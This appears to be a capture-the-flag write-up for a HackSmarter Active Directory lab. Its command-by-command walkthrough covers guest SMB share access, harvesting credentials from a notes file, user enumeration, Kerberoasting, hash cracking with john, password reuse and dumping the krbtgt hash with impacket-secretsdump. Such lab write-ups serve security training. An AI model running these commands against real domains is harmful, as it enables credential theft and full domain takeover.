# URL
https://www.hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b
# Concepts
* guest access shares
* Kerberos username enumeration
# Method of solve
## Starting Scans
We're told from the challenge description that these are the open ports
```
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
9389/tcp  open  adws
```
## Initial Access
* on this system, there is guest access with the SMB service
```
nxc smb 10.0.29.82 -u guest -p ""
```
* this lets know that the domain for this challenge is `DRY.MARTINI.BARS`, so we add it to our `/etc/hosts` file
* we can enumerate shares with the guest account
```
nxc smb DRY.MARTINI.BARS -u guest -p "" --shares
```
* there is a `notes` fileshare that we have read and write access to
* we gain access to it through the `smbclient` command
```
smbclient -U guest //DRY.MARTINI.BARS/notes
```
* in that share there is a `notes.txt` file which contains credentials: `mprice:*martini*`
* with these credentials, we enumerate the rest of the users on the system:
```
nxc smb DRY.MARTINI.BARS -u mprice -p "*martini*" --users
```
* this lets us know there are two other accounts that are worth investigating, `athena.t0` and `ATHENA_SVC`
* we also try Kerberoasting with the account that we've compromised:
```
nxc ldap DRY.MARTINI.BARS -u mprice -p "*martini*" --kerberoasting output.txt
```
* so we find that the `ATHENA_SVC` account has been Kerberoasted, which means that we can try to crack this hash
```
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt output.txt
```
* now we have the `ATHENA_SVC` account's password `1dirtymartini`
* this account has winrm access:
```
nxc winrm DRY.MARTINI.BARS -u "ATHENA_SVC" -p "1dirtymartini"
```
## Privilege Escalation
* it turns out that the other Athena account shares a password with the `ATHENA_SVC` account
* this account `athena.t0` is an admin-level account
* this means we can achieve our goal, getting the NT hash of the `krbtgt` account, using the `impacket-secretsdump` tool
```
impacket-secretsdump 'athena.t0:1dirtymartini@DRY.MARTINI.BARS'
```
* and we're done
